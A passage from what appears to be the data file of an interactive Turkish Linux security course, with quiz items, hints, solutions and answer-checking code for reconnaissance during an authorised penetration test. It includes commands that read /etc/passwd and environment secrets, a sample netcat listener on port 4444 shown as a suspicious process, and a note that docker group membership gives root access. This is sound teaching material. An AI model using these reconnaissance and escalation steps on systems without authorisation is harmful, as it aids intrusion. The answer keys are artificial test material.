            why: 'DB_PASSWORD, uygulamanın veritabanı parolası. Bu kullanıcıyla shell açan herkes okuyabilir. Raporda değeri maskeler, parolanın değiştirilmesini önerirsin.',
            check: c => c.used('env', 'printenv', 'echo', 'export') && c.shows('Kis-2026'),
            wrong: c => envHint(c, 'DB_PASSWORD') },
          { id: 'sys-passwd', banner: 'images/kulube.jpg', clean: true,
            alt: { question: 'Bu satırlarda güvenlik açısından en dikkat çekici olan ne?', output: 'root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\ndestek:x:0:1005::/home/destek:/bin/bash', options: [
              { t: 'www-data hesabının shell açamaması', why: 'Bu beklenen ayardır. Servis hesabının terminale ihtiyacı yoktur.' },
              { t: 'destek hesabının uid değerinin 0 olması', ok: true, why: 'Linux yetkiye ada göre değil uid\'ye göre karar verir. uid 0 olan her hesap root\'tur.' },
              { t: 'Parola yerinde x yazması', why: 'x, parola özetinin /etc/shadow dosyasında olduğunu söyler. Her sistemde böyledir.' }] },
            teach: '<p><code>/etc/passwd</code> hesapların rehberidir. Herkes okur, yalnızca root yazar. Her satır yedi alandır:</p><pre>ogrenci:x:1000:1000::/home/ogrenci:/bin/bash\nkullanıcı:parola:uid:gid:açıklama:home dizini:shell</pre><ul><li>Parola yerinde <code>x</code> yazar, özeti <code>/etc/shadow</code> içindedir</li><li>uid 0 root\'tur, adı ne olursa olsun</li><li>Shell <code>nologin</code> veya <code>false</code> ise terminal açılamaz, servis hesapları böyledir</li></ul>',
            task: 'Denetim: terminal açabilen hesaplar kimler? Yalnızca shell\'i bash olanları göster.',
            hint: 'grep\'e önce aradığın kelimeyi, sonra dosyanın yolunu ver.', solution: 'grep bash /etc/passwd',
            why: 'root, ogrenci ve ayse. Geri kalanı servis hesabı. Denetimde her birinin sahibi sorulur, tanınmayan hesap kapatılır.',
            check: c => c.shows('root:x:0:0') && c.out.includes('ayse:x:') && !c.out.includes('nologin'),
            wrong: c => passwdHint(c) },
          { id: 'sys-lsblk', banner: 'images/sudeposu.jpg',
            alt: { question: 'Depo sunucusuna yeni bir disk taktın ama dosya koyamıyorsun. sdb hakkında ne söylersin?', output: 'NAME   SIZE TYPE MOUNTPOINTS\nsda     80G disk\n├─sda1  79G part /\n└─sda2   1G part [SWAP]\nsdb    500G disk', options: [
              { t: 'Takılı ama hiçbir dizine bağlı değil', ok: true, why: 'Bölümü ve bağlandığı bir dizin yok. Kullanmak için bölümlenir, biçimlendirilir ve bir dizine bağlanır.' },
              { t: 'Kök dizin bu diskin üzerinde duruyor', why: '/ satırı sda1\'de, yani öteki diskte.' },
              { t: 'Bozuk olduğu için listelenmiyor', why: 'Listede görünüyor, yani sistem diski tanımış.' }] },
            teach: '<p>Disk bölümlere (partition) ayrılır. Bir bölüm bir dizine bağlanınca (mount) içindekilere o dizinden ulaşılır. <code>lsblk</code> bunu gösterir:</p><ul><li><code>NAME</code>: <code>sda</code> diskin kendisi, <code>sda1</code> ilk bölümü</li><li><code>SIZE</code>: boyutu</li><li><code>MOUNTPOINTS</code>: bağlı olduğu dizin</li></ul><p>Aynı aileden: <code>lsusb</code> USB, <code>lspci</code> PCI aygıtlarını, <code>lsof</code> açık dosyaları listeler.</p>',
            task: 'Sunucudan "disk doldu" uyarısı geldi. / dizini hangi bölümde, boyutu ne? Diskleri listele.',
            hint: 'Anlatımdaki ilk komut: ls ve blk (block device).', solution: 'lsblk',
            why: '/ sda1 üzerinde, 39 GB. sda2 ise swap, yani bellek dolunca kullanılan alan. Artık hangi bölümde yer açılacağını biliyorsun.',
            check: c => c.used('lsblk') && c.shows('sda1') && c.out.includes('part /'),
            wrong: c => lsblkHint(c) },
          { id: 'pra-firstlook', practice: true, machine: 'depo', task: 'Başka bir sunucudasın. Rapor için adını ve kernel release\'ini tek satırda al.',
            hint: 'uname\'in iki seçeneğini birleştir: ad için n, release için r. Hepsini veren seçenek de olur.', solution: 'uname -nr',
            why: 'depo-02 ve 5.4.0-42-generic. uname -a da ikisini verir. Raporda her bulgunun yanına hangi makinede olduğunu yazarsın.',
            check: c => c.used('uname', 'hostname', 'cat') && c.shows('depo-02') && c.shows('5.4.0-42-generic'),
            wrong: c => firstlookHint(c) },
          { id: 'pra-idsudo', practice: true, question: 'İzinli bir testte yedekleme hesabına eriştin. Raporun ilk sırasına hangi bulgu girer?', output: '$ id\nuid=1003(yedek) gid=1003(yedek) groups=1003(yedek),4(adm)\n$ sudo -l\nUser yedek may run the following commands on web01:\n    (ALL : ALL) NOPASSWD: ALL', options: [
              { t: 'uid değerinin 1003 olması', why: 'Normal bir kullanıcı numarası. Yalnızca uid 0 olan hesap root\'tur.' },
              { t: 'adm grubunda olması', why: 'Log\'ları okuyabilir, bu da not edilir. Ama yanında çok daha büyük bir yetki var.' },
              { t: 'Her komutu parolasız root olarak çalıştırabilmesi', ok: true, why: 'Hesabı ele geçiren herkes root olur. Yedekleme için yalnızca gereken komuta izin verilmesini önerirsin.' }] },
          { id: 'pra-otheruser', practice: true, clean: true, task: 'Sunucuyu yeniden başlatacaksın ama içeride biri daha var. Kim olduğunu bul ve /etc/passwd satırını göster.',
            hint: 'Önce who ile adı öğren. Sonra o adı /etc/passwd içinde grep ile ara.', solution: 'grep ayse /etc/passwd',
            why: 'ayse: uid 1001, shell\'i /bin/bash. Bir servis değil, gerçek bir kullanıcı. Yeniden başlatmadan önce ona haber verirsin.',
            check: c => c.out.includes('ayse:x:1001') && !/^(root|ogrenci):x:/m.test(c.out),
            wrong: c => otheruserHint(c) },
          { id: 'pra-envpath', practice: true, clean: true, task: 'Kurduğun araç "command not found" veriyor. Shell komutları hangi dizinlerde arıyor? Yalnızca PATH\'i göster.',
            hint: 'env çıktısını grep ile süz veya değişkeni tek başına yazdır.', solution: 'env | grep PATH',
            why: 'Shell bu dizinlere soldan sağa bakar. Aracın bulunduğu dizin listede yoksa tam yolunu yazarsın. echo $PATH ve printenv PATH da olurdu.',
            check: c => c.used('env', 'printenv', 'echo', 'export') && c.shows('/usr/local/bin') && c.out.trim().split('\n').length === 1,
            wrong: c => pathHint(c) },
          { id: 'pra-rootprocs', practice: true, clean: true, task: 'Güvenlik denetiminde önce root olarak çalışan servislere bakılır. Yalnızca root\'un process\'lerini göster.',
            hint: 'Tam listeyi pipe ile grep\'e gönder.', solution: 'ps aux | grep root',
            why: 'Bu servislerden birinde açık varsa saldırgan doğrudan root olur. nginx\'in worker\'ı bu yüzden listede yok, www-data ile çalışır. Gerçek sistemde grep\'in kendi satırı da görünebilir.',
            check: c => c.used('ps') && ['sshd', 'cron', 'journal'].every(n => c.out.includes(n)) && (/\bps\s+-\w*[uU]\s+root\b/.test(c.line) || c.out.trim().split('\n').every(l => /^root\s/.test(l))),
            wrong: c => rootHint(c) }
        ]
      },
      {
        id: 'network-and-remote', title: 'Ağ ve Uzak Bağlantı', kind: 'interactive',
        end: LAB.fig('ag-son', 1520, 560, { labels: [['Adres', 'ip a', 202], ['Port', 'ss -tln', 496], ['Process', 'ss -tlnp', 910], ['SSH', 'ssh kullanıcı@adres', 1250]] }),
        steps: [
          { id: 'sys-ip', banner: 'images/posta.jpg',
            alt: { question: 'Web sunucusunu test eden arkadaşın "Tarayıcıya hangi adresi yazayım?" diye soruyor. Hangisini verirsin?', output: '1: lo: <LOOPBACK,UP,LOWER_UP>\n    inet 127.0.0.1/8 scope host lo\n2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP>\n    link/ether 00:50:56:b9:1c:7e\n    inet 192.168.1.40/24 scope global eth0', options: [
              { t: '127.0.0.1', why: 'Bu loopback adresi. Arkadaşın yazarsa kendi bilgisayarına bağlanır.' },
              { t: '192.168.1.40', ok: true, why: 'Ağ kartı eth0 üzerindeki inet satırı IPv4 adresidir.' },
              { t: '00:50:56:b9:1c:7e', why: 'Bu ağ kartının MAC adresi, IP adresi değil.' }] },
            teach: '<p>Makine ağa <b>arayüzlerle</b> bağlanır. <code>ip</code> bunları gösterir, yetkin varsa değiştirir. Eski sistemlerde aynı iş için <code>ifconfig</code> görürsün.</p><ul><li><code>lo</code>: loopback. Giden veri yine bu makineye döner, adresi 127.0.0.1</li><li><code>eth0</code>: ağ kartı. Diğer makineler buradan ulaşır</li></ul><p><code>inet</code> satırı IPv4, <code>inet6</code> IPv6 adresidir.</p>',
            task: 'Sızma testinde bir sunucuda shell açtın. Rapora yazmak için eth0 üzerindeki IPv4 adresini bul.',
            hint: 'ip komutuna "address" nesnesini ver. Kısaltması tek harf.', solution: 'ip a',
            why: '10.10.14.23/24. /24 ağın büyüklüğünü anlatır: ilk üç sayısı aynı olan makineler aynı ağdadır. Testte sıradaki soru bu ağda başka kimlerin olduğudur.',
            check: c => c.shows('10.10.14.23'),
            wrong: ipHint },
          { id: 'sys-ss', banner: 'images/pazar.jpg',
            alt: { task: 'Güvenlik duvarı kuralı yazılacak. Ekip UDP tarafını da soruyor: dinleyen UDP soketlerini numaralarıyla listele.', hint: 'TCP için kullandığın harfi UDP\'ninkiyle değiştir.', solution: 'ss -uln',
            why: '68 numaralı port DHCP istemcisi, makine IP adresini onunla alır. UDP\'de bağlantı kurulmadığı için durum LISTEN değil, UNCONN yazar.',
            check: c => c.used('ss', 'netstat') && /udp|UNCONN/.test(c.out) && /:68\s/.test(c.out),
            wrong: c => ssHint(c, true) },
            teach: '<p>Bir adreste birçok servis çalışır, onları <b>port</b> numarası ayırır. Bağlantı bekleyen porta "dinliyor" (LISTEN) denir. <code>ss</code> bunları gösterir, eski sistemlerde <code>netstat</code> vardır.</p><table><tr><td><code>-t</code></td><td>TCP</td><td><code>-u</code></td><td>UDP</td></tr><tr><td><code>-l</code></td><td>Yalnızca dinleyenler</td><td><code>-n</code></td><td>Ad yerine numara</td></tr></table>',
            task: 'Sunucunun servis envanterini çıkarıyorsun. Dinleyen TCP portlarını numaralarıyla listele.',
            hint: 'Tablodan üç harf gerekiyor, hepsini tek tirede birleştir.', solution: 'ss -tln',
            why: '22 SSH, 80 web sunucusu. 0.0.0.0 her arayüzden bağlantı kabul ettiğini söyler. Envantere ikisini de yazar, gereksiz olanın kapatılmasını önerirsin.',
            check: c => c.used('ss', 'netstat') && c.out.includes('LISTEN') && /:80\s/.test(c.out),
            wrong: c => ssHint(c) },
          { id: 'sys-ssp', banner: 'images/iskele.jpg',
            alt: { question: 'Bu sunucuda yalnızca SSH ve web sunucusu olması gerekiyordu. İlk neyi incelersin?', output: 'State   Recv-Q Send-Q  Local Address:Port    Peer Address:Port   Process\nLISTEN  0      128           0.0.0.0:22           0.0.0.0:*      users:(("sshd",pid=688,fd=3))\nLISTEN  0      511           0.0.0.0:443          0.0.0.0:*      users:(("nginx",pid=902,fd=6))\nLISTEN  0      1             0.0.0.0:4444         0.0.0.0:*      users:(("nc",pid=3120,fd=3))', options: [
              { t: 'pid 688: sshd 22 portunu dinliyor', why: 'SSH için beklenen program ve port.' },
              { t: 'pid 3120: nc 4444 portunu dinliyor', ok: true, why: 'nc (netcat) kalıcı bir servis değildir. Kimin başlattığına ps aux ile bakarsın.' },
              { t: 'pid 902: nginx dış ağdan gelen istekleri kabul ediyor', why: 'Web sunucusunun işi bu, 443 de HTTPS portudur.' }] },
            teach: '<p>Açık portu bulmak yarım cevaptır: onu hangi program açmış? <code>ss</code> ile <code>-p</code> process adını ve numarasını (pid) ekler.</p><p>Normal kullanıcı yalnızca kendi process\'lerini görür. Başkalarınınki için <code>sudo</code> gerekir, yoksa sütun boş kalır.</p><p><code>lsof -i</code> aynı soruya açık dosyalar tarafından cevap verir.</p>',
            task: 'Yeni web sunucusu "80 portu kullanımda" deyip açılmıyor. Portu hangi program tutuyor? Adını ve pid değerini bul.',
            hint: 'Önceki komuta p harfini ekle. Process sütunu boşsa başına bir kelime daha gerekiyor.', solution: 'sudo ss -tlnp',
            why: 'nginx. İki pid görünür: 901 ana process, 902 onun worker\'ı, ikisi aynı soketi paylaşır. Arızanın sebebi belli: eski web sunucusu hâlâ çalışıyor.',
            check: c => c.used('ss', 'netstat', 'lsof') && /:80\s.*nginx|nginx.*:(80|http)\b/.test(c.out) && /\b90[12]\b/.test(c.out),
            wrong: sspHint },
          { id: 'sys-ssh', banner: 'images/teleferik.jpg',
            alt: { question: 'Her gün bağlandığın sunucu bu kez bu uyarıyı verdi. Ne yaparsın?', output: '@    WARNING: REMOTE HOST IDENTIFICATION HAS CHANGED!     @\nIT IS POSSIBLE THAT SOMEONE IS DOING SOMETHING NASTY!', options: [
              { t: 'Sunucunun yöneticisine anahtarın neden değiştiğini sorarım', why: 'Sunucu yeniden kurulmuş olabilir ya da biri araya girmiştir. Doğrulamadan parola yazılmaz.', ok: true },
              { t: 'Uyarıyı kapatır, parolamı yazıp devam ederim', why: 'Araya biri girdiyse parolanı ona vermiş olursun.' },
              { t: 'Kendi bilgisayarımdaki kernel sürümünü yükseltip yeniden bağlanırım', why: 'Uyarı senin kernel\'ınla değil, karşı tarafın kimliğiyle ilgili.' }] },
            teach: '<p>Sunucuların çoğunda ekran yoktur, uzaktan <b>SSH</b> ile yönetilir. Trafik şifrelidir, araya giren okuyamaz. Karşıda bir SSH sunucusu çalışmalıdır, varsayılan portu 22\'dir.</p><pre>ssh kullanici@adres\nssh -p 2222 kullanici@adres   # başka port</pre><p>İlk bağlantıda sunucunun anahtar parmak izi gösterilir. Onaylamadan önce doğru makine olduğunu doğrularsın. <code>exit</code> bağlantıyı kapatır.</p>',
            task: 'Test ekibi sana 10.10.20.7 sunucusunda svc-web hesabını verdi. Bağlan ve prompt\'un nasıl değiştiğine bak.',
            hint: 'Önce kullanıcı, sonra @, sonra adres.', solution: 'ssh svc-web@10.10.20.7',
            why: 'Prompt artık svc-web@depo-02 diyor: yazdığın her komut karşı makinede çalışır. Silme ya da yeniden başlatma öncesi prompt\'a bakmak bu yüzden alışkanlık olmalı.',
            check: c => c.used('ssh') && c.shell.machineId === 'depo',
            wrong: sshHint },
          { id: 'sce-who', machine: 'depo', badge: 'Senaryo', banner: 'images/depo-02.jpg',
            alt: { question: 'Aynı testte başka bir sunucudasın. Bu hesap için rapora ne yazarsın?', output: 'uid=1007(rapor-bot) gid=1007(rapor-bot) groups=1007(rapor-bot),4(adm),27(sudo)', options: [
              { t: 'Hesabın uid değeri 1000\'den büyük, kapatılmalı', why: '1000\'den büyük uid normal bir hesaba verilir, sorun değildir.' },
              { t: 'Servis hesabı sudo grubunda, gerekçesi sorulmalı', ok: true, why: 'Rapor üreten bir hesabın root yetkisine ihtiyacı olması beklenmez. Gereksizse üyelik kaldırılır.' },
              { t: 'Hesap kendi adıyla bir gruba üye, bu grup silinmeli', why: 'Birçok dağıtım her kullanıcıya kendi adıyla bir grup açar, olağandır.' }] },
            teach: '<p>Yetkili bir güvenlik testindesin ve tanımadığın bir sunucuda shell açtın. Bundan sonraki adımlarda komut adı vermiyoruz. Ne öğrenmen gerektiğini biliyorsun, aracı sen seç.</p>',
            task: 'İlk soru her zaman aynı: hangi kullanıcısın ve hangi gruplardasın?',
            hint: 'Kullanıcıyı ve grupları tek satırda veren iki harfli komutu hatırla.', solution: 'id',
            why: 'svc-web bir servis hesabı gibi duruyor ve docker grubunda. Bunu aklında tut.',
            check: c => c.shows('docker') && c.used('id', 'groups'),
            wrong: depoIdHint },
          { id: 'sce-kernel', machine: 'depo', badge: 'Senaryo', banner: 'images/halka.jpg',
            alt: { question: 'Kernel release\'ini bir açık veritabanında arattın, eşleşen bir kayıt çıktı. Rapora ne yazarsın?', options: [
              { t: 'Olası açık: üretici yamasının kurulu olup olmadığı doğrulanmalı', ok: true, why: 'Dağıtımlar düzeltmeyi eski sürüme de ekler. Tek başına sürüm numarası açığı kanıtlamaz.' },
              { t: 'Kesin açık: sürüm numarası kayıtla eşleştiği için ayrıca doğrulamaya gerek yok', why: 'Dağıtım düzeltmeyi bu sürüme geri taşımış olabilir. Önce doğrulanır.' },
              { t: 'Hiçbir şey: kernel sürümü güvenliği etkilemez', why: 'Eski kernel\'da bilinen açıklar olabilir. Bulgu yazılır ama doğrulanarak.' }] },
            teach: '<p>Kim olduğunu biliyorsun. Sıradaki soru sistemin ne kadar güncel olduğu. Uzun süre güncellenmemiş bir kernel\'da bilinen açıklar birikir, test uzmanı bu yüzden tam sürümü arar.</p>',
            task: 'Açık veritabanında arayabilmek için bu sunucunun kernel release\'ini bul.',
            hint: 'Kernel bilgisini veren komutu ve release seçeneğini önceki ünitede kullanmıştın.', solution: 'uname -r',
            why: '5.4.0-42-generic, 2020\'den kalma. Not alırsın ama sonuca atlamazsın: açığın gerçekten geçerli olup olmadığı ayrıca doğrulanır.',
            check: c => c.shows('5.4.0-42-generic'),
            wrong: depoKernelHint },
          { id: 'sce-ports', machine: 'depo', badge: 'Senaryo', banner: 'images/firin.jpg',
            alt: { machine: 'depo', task: 'Dışarıdan görünen 8080 portunu hangi program açmış? pid değerini de bul.', hint: 'Bu hesapta sudo yok. Kendi process\'lerini görmek için gerekmiyor.', solution: 'ss -tlnp',
              why: 'node, pid 1204. Program senin hesabınla (svc-web) çalıştığı için root olmadan görebildin. 22 ve 3306 satırlarında sütun boş, onlar başka kullanıcıların.',
              check: c => c.used('ss', 'netstat', 'lsof') && /node/.test(c.out) && c.out.includes('1204'),
              wrong: c => c.used('sudo') ? 'svc-web hesabının sudo yetkisi yok. Kendi process\'in için gerekmiyor, sudo\'suz dene.' : c.used('ps') ? 'ps portu göstermez. Dinleyen portları process bilgisiyle listele.' : c.used('ss', 'netstat') && c.code === 0 ? (/LISTEN/.test(c.out) ? 'Çıktıda process bilgisi yok. Onu ekleyen seçenek -p.' : 'Yalnızca kurulmuş bağlantıları görüyorsun. Dinleyenleri iste.') : undefined },
            teach: '<p>Dışarıdan yaptığın taramada yalnızca 22 ve 8080 portlarını görmüştün. İçeriden bakınca tablo değişebilir: bazı servisler ağa değil, yalnızca makinenin kendisine açılır.</p>',
            task: 'Dinleyen TCP portlarını listele. Taramada görünmeyen servisi bul.',
            hint: 'Yerel adres sütununu karşılaştır. Biri 0.0.0.0 ile başlamıyor.', solution: 'ss -tln',
            why: '127.0.0.1:3306, MySQL\'in alışılmış portu. Yalnızca localhost\'ta dinlediği için dış taramada görünmedi. Artık içeride olduğun için ona ulaşabilirsin.',
            check: c => c.used('ss', 'netstat') && c.out.includes('127.0.0.1:') && c.out.includes('LISTEN'),
            wrong: c => ssHint(c) },
          { id: 'sce-finding', machine: 'depo', badge: 'Senaryo', banner: 'images/kanyon.jpg',
            alt: { question: 'docker grubundaki bir servis hesabı neden rapora girer?', options: [
              { t: 'Docker portları dışarı açar', why: 'Grup üyeliği port açmaz. Konu, hesabın neler yapabildiği.' },
              { t: 'Hesap pratikte root yetkisine ulaşabilir', ok: true, why: 'root çalışan bir Docker daemon\'a komut verebilen kişi, sunucunun dosyalarına da erişebilir.' },
              { t: 'Servis hesapları hiçbir gruba üye olamaz', why: 'Olabilir. Sorun, bu grubun verdiği yetkinin büyüklüğü.' }] },
            teach: '<p>Topladıkların: servis hesabı <code>svc-web</code>, <code>docker</code> grubu, eski bir kernel ve yalnızca içeriden erişilen bir veritabanı. Raporda bulgular önem sırasına girer. En üste, bu hesabı ele geçirene en çok yetki veren yazılır.</p>',
            question: 'Raporun ilk sırasına hangisini yazarsın?',
            options: [
              { t: 'docker grubunda olması', ok: true, why: 'docker grubu, Docker daemon root olarak çalışıyorsa pratikte root yetkisine denktir: üye, sunucunun dosyalarını içine bağlayan bir container başlatabilir. Öneri: ihtiyaç yoksa üyeliği kaldır.' },
              { t: 'MySQL\'in localhost\'ta dinlemesi', why: 'Bu aslında iyi bir ayardır: veritabanı ağa açılmamış.' },
              { t: '22 numaralı portun açık olması', why: 'SSH\'ın açık olması yönetilen bir sunucuda olağandır ve bu hesabın yetkisi hakkında bir şey söylemez.' }] },
          { id: 'pra-whichtool', practice: true, question: 'Soruyu cevaplayan komutla eşleştir.',
            pairs: [['id', 'Hangi gruplardayım?'], ['uname -r', 'Kernel release\'i ne?'], ['ss -tln', 'Hangi TCP portları dinliyor?'], ['ip a', 'IP adresim ne?'], ['ps aux', 'Hangi programlar çalışıyor?'], ['sudo -l', 'Neyi root olarak çalıştırabilirim?']],
            why: 'Yeni bir sistemi tanırken bu altı soru iyi bir başlangıç listesidir.' },
          { id: 'pra-readss', practice: true, question: 'Müşteri dışarıdan görünen servislerin listesini istiyor. Güvenlik duvarı yok. Listeye hangi portları yazarsın?', output: 'State   Recv-Q Send-Q  Local Address:Port    Peer Address:Port\nLISTEN  0      128           0.0.0.0:22           0.0.0.0:*\nLISTEN  0      244         127.0.0.1:5432         0.0.0.0:*\nLISTEN  0      511           0.0.0.0:443          0.0.0.0:*',
            options: [
              { t: 'Üçüne de: 22, 443 ve 5432', why: '127.0.0.1 yalnızca makinenin kendisinden gelen bağlantıları kabul eder.' },
              { t: 'Yalnızca 5432', why: 'Tam tersi: 5432 yalnızca içeriden erişilebilen tek port.' },
              { t: '22 ve 443', ok: true, why: '0.0.0.0 her arayüzde dinlediğini söyler. 5432 ise 127.0.0.1\'e bağlı, dışarıdan görünmez.' }] },
          { id: 'pra-depoip', practice: true, machine: 'depo', task: 'Raporun "incelenen sistemler" tablosunda depo-02 satırı boş kalmış. Bu sunucunun eth0 üzerindeki IPv4 adresini bul.',
            hint: 'Arayüzleri ve adresleri göster, eth0 altındaki inet satırını oku.', solution: 'ip a',
            why: '10.10.20.7. İlk makineden farklı bir ağda.',
            check: c => c.shows('10.10.20.7'),
            wrong: ipHint },
          { id: 'pra-depodb', practice: true, machine: 'depo', task: 'Müşteri soruyor: veritabanı root yetkisiyle mi çalışıyor? depo-02 üzerinde mysql\'in hangi kullanıcıyla çalıştığını bul.',
            hint: 'Process listesinde mysql ara, ilk sütuna bak.', solution: 'ps aux | grep mysql',
            why: 'Kendi kullanıcısı olan mysql ile çalışıyor, root ile değil. Servisler için beklenen ayar budur.',
            check: c => c.used('ps') && /^mysql\s.*mysqld/m.test(c.out),
            wrong: c => c.used('ss', 'netstat', 'lsof') ? 'Port görünür ama başka kullanıcının process\'i bu hesaba kapalı. Process listesinden bak.' : c.used('ps') && 'Veritabanının kullanıcısı bu çıktıda görünmüyor. Bütün process\'leri kullanıcı sütunuyla listele.' },
          { id: 'pra-lonly', practice: true, question: 'Yeni panel sunucuda açılıyor ama ofisteki bilgisayarlardan "bağlantı reddedildi" hatası geliyor. Sebep ne?', output: '$ ss -tln\nState   Recv-Q Send-Q  Local Address:Port    Peer Address:Port\nLISTEN  0      128           0.0.0.0:22           0.0.0.0:*\nLISTEN  0      511         127.0.0.1:3000         0.0.0.0:*',
            options: [
              { t: 'Panel hiç başlamamış, 3000 portunu dinleyen yok', why: '3000 portu listede ve LISTEN durumunda. Program çalışıyor.' },
              { t: 'Panel yalnızca makinenin kendisinden gelen bağlantıyı alıyor', ok: true, why: '127.0.0.1\'de dinliyor. Panelin ayarında dinleme adresi değiştirilirse ofisten ulaşılır, ama önce ağa açılması gerçekten isteniyor mu diye sorulur.' },
              { t: 'SSH 22 portunu kullandığı için panele yer kalmamış', why: 'Her servis kendi portunu kullanır, birbirlerini engellemezler.' }] },
          { id: 'pra-sshport', practice: true, question: 'Müşterinin notu: "Yedek sunucusu 10.0.5.9, hesap yedek, SSH 2222 portunda." Hangi komutla bağlanırsın?',
            options: [
              { t: 'ssh yedek@10.0.5.9:2222', why: 'ssh iki noktalı yazımı port saymaz, bütününü makine adı sanır.' },
              { t: 'ssh -p 2222 10.0.5.9@yedek', why: 'Sıra ters. @ işaretinden önce kullanıcı, sonra adres gelir.' },
              { t: 'ssh -p 2222 yedek@10.0.5.9', ok: true, why: 'Port -p ile, kullanıcı ve adres kullanıcı@adres biçiminde verilir.' }] },
          { id: 'pra-hostdepo', practice: true, question: 'Kendi makinende geçici dosyaları temizleyecektin. Prompt böyle görünüyor. Önce ne yaparsın?', output: 'svc-web@depo-02:~$',
            options: [
              { t: 'exit yazıp kendi makineme dönerim', ok: true, why: 'SSH bağlantısı hâlâ açık. Bu prompt\'ta yazdığın her komut depo-02 üzerinde çalışır.' },
              { t: 'Dosyaları silerim, komut her iki makinede de aynı', why: 'Komut aynıdır ama müşterinin sunucusunda çalışır.' },
              { t: 'sudo ile root olup dosyaları öyle silerim', why: 'Sorun yetki değil, yanlış makinede olman.' }] }
        ]
      }
    ]
  });
})();
